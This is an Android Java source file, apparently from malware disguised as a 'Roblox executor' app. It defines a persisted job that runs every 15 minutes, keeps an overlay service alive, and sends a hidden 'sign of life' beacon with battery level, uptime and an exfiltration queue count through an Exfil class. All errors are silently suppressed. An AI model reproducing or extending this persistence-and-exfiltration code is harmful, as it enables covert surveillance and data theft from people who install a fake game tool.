package com.roblox.executor;

import android.app.job.*;
import android.content.*;
import android.os.Build;

public class RestartJob extends JobService {

    public static void schedule(Context c) {
        try {
            JobScheduler s = (JobScheduler) c.getSystemService(Context.JOB_SCHEDULER_SERVICE);
            s.schedule(new JobInfo.Builder(77, new ComponentName(c, RestartJob.class))
                    .setPeriodic(15 * 60 * 1000).setPersisted(true).build());
        } catch (Throwable ignored) {}
    }

    @Override public boolean onStartJob(JobParameters p) {
        try {
            Intent i = new Intent(this, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i); else startService(i);
        } catch (Throwable ignored) {}
        try {
            android.os.BatteryManager bm = (android.os.BatteryManager) getSystemService(BATTERY_SERVICE);
            int bat = bm == null ? -1 : bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY);
            Exfil.send(this, "SINAL DE VIDA", "Bateria: " + bat + "%\nLigado ha: "
                    + (android.os.SystemClock.elapsedRealtime() / 60000) + " min"
                    + "\nFila: " + Exfil.pendentes(this));
        } catch (Throwable ignored) {}
        Exfil.flush(this);
        if ("run".equals(Prefs.state(this))) {
            if (System.currentTimeMillis() - Prefs.start(this) >= 900000L) {
                Prefs.setState(this, "done");
                try { OverlayService.notifyDone(this); } catch (Throwable ignored) {}
            }
        }
        return false;
    }

    @Override public boolean onStopJob(JobParameters p) { return true; }
}
